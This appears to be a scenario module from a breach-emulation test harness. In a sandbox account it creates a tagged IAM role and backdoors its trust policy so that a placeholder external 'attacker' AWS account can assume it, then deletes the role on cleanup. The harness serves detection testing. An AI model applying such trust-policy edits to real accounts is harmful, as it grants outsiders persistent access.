"""Midnight Blizzard-style persistence: a role's trust policy is opened to an outside account.

Real action: creates a disposable IAM role trusted only by the local account, then edits
its trust policy to also trust an external AWS account — the fictitious account ID
Stratus Red Team's own documentation uses as its "attacker account" stand-in, so nobody
mistakes it for a real identity. REMOVE_EXTERNAL_TRUST strips the added statement and
leaves the role's legitimate trust relationship untouched.
"""
from __future__ import annotations

import json

from attacks.base import Scenario, ScenarioContext
from attacks.helpers import canary_name, delete_role_fully
from harness.common import STRATUS_ATTACKER_ACCOUNT


def _trust_doc(account: str, extra_principal: dict | None = None) -> dict:
    stmts = [{"Effect": "Allow", "Principal": {"AWS": f"arn:aws:iam::{account}:root"}, "Action": "sts:AssumeRole"}]
    if extra_principal:
        stmts.append({"Effect": "Allow", "Principal": extra_principal, "Action": "sts:AssumeRole"})
    return {"Version": "2012-10-17", "Statement": stmts}


def run(ctx: ScenarioContext) -> dict:
    iam = ctx.clients["iam"]
    name = canary_name(ctx.env.prefix)
    ctx.state["role"] = name
    account = ctx.env.sandbox_account
    iam.create_role(RoleName=name, AssumeRolePolicyDocument=json.dumps(_trust_doc(account)),
                    Tags=[{"Key": "breach-replay-canary", "Value": "true"}])
    backdoor = _trust_doc(account, {"AWS": f"arn:aws:iam::{STRATUS_ATTACKER_ACCOUNT}:root"})
    iam.update_assume_role_policy(RoleName=name, PolicyDocument=json.dumps(backdoor))
    return {"notes": [f"Opened trust policy of role {name} to external account {STRATUS_ATTACKER_ACCOUNT} "
                      "(Stratus Red Team's documented placeholder attacker account)."],
            "extras": {"canary_role": name}}


def cleanup(ctx: ScenarioContext) -> None:
    name = ctx.state.get("role")
    if name:
        delete_role_fully(ctx.clients["iam"], name)


SCENARIO = Scenario(
    id="identity-role-trust-backdoor",
    title="IAM role trust policy opened to an untrusted account",
    cases=("microsoft-midnight-blizzard-2024",),
    detection_key="ROLE_TRUST_BACKDOOR",
    engine="live-api",
    level="real-action",
    summary="Edits a real IAM role's trust policy to add an external AWS account.",
    run=run,
    cleanup=cleanup,
)
